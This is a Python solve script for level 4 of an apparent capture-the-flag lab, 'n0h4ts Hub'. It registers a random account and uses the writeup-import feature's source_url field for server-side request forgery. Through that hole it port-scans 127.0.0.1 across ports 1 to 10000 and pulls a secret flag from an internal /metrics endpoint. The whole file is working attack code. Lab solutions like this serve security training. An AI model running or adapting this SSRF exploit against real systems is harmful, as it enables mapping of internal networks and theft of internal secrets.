#!/usr/bin/env python3
"""
n0h4ts Hub — Level 4 (SSRF) solve script.
1. Confirms SSRF by pointing source_url at 127.0.0.1
2. Scans ports 1-10000 to find the internal service
3. Fetches the flag from the internal endpoint
"""

import requests
import random
import string
import sys
import json

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:9901"
PORT_RANGE = range(1, 10001)

s = requests.Session()

username = "solver_" + "".join(random.choices(string.ascii_lowercase, k=6))
password = "solvepass1"

r = s.post(f"{BASE}/api/auth/register", json={"username": username, "password": password})
r.raise_for_status()
print(f"[+] Registered as {username}")

def import_url(url):
    r = s.post(f"{BASE}/api/writeups/import", json={"source_url": url}, timeout=10)
    return r

# Step 1: confirm SSRF
print(f"\n[*] Step 1 — Confirming SSRF...")
r = import_url("http://127.0.0.1/")
if r.ok and "n0h4ts" in r.json().get("preview", ""):
    print(f"[+] SSRF confirmed: server returned its own HTML")
else:
    print(f"[-] Unexpected response: {r.text[:200]}")

# Step 2: port scan
print(f"\n[*] Step 2 — Scanning ports 1–10000 on 127.0.0.1...")
open_ports = []
for port in PORT_RANGE:
    try:
        r = import_url(f"http://127.0.0.1:{port}/")
        data = r.json()
        # Closed ports return a "Failed to fetch" error; open ports return a preview
        if r.ok and "preview" in data:
            print(f"[+] Port {port} is open — response length: {len(data['preview'])}")
            open_ports.append(port)
    except Exception:
        pass

print(f"[+] Open ports found: {open_ports}")

# Step 3: probe the root of each open port
print(f"\n[*] Step 3 — Probing open ports...")
for port in open_ports:
    r = import_url(f"http://127.0.0.1:{port}/")
    if r.ok:
        print(f"[+] Port {port} root: {r.json().get('preview', '')[:120]}")

# Step 4: fetch /metrics (standard Prometheus/monitoring endpoint)
print(f"\n[*] Step 4 — Fetching /metrics from open ports...")
for port in open_ports:
    r = import_url(f"http://127.0.0.1:{port}/metrics")
    if r.ok:
        preview = r.json().get("preview", "")
        try:
            data = json.loads(preview)
            if "secret" in data:
                print(f"[+] FLAG 4: {data['secret']}")
        except Exception:
            print(f"[+] Response from port {port}/metrics: {preview[:200]}")
